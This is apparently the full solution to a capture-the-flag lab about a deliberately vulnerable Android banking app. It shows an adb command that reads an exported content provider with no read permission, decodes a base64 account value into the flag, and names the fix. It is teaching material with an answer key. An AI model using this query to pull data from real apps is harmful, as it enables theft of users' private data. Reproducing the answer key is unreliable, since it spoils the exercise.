**Full solution.** The exported provider has no read permission, so any caller can dump it:
```bash
adb shell content query --uri content://org.masdojo.vaultbank.provider/accounts
echo '<row 3 account value>' | base64 -d; echo
```
Submit the decoded `FLAG{...}`. Seeded per learner. Fix: `android:exported="false"`, or guard it with a signature-level `readPermission`.
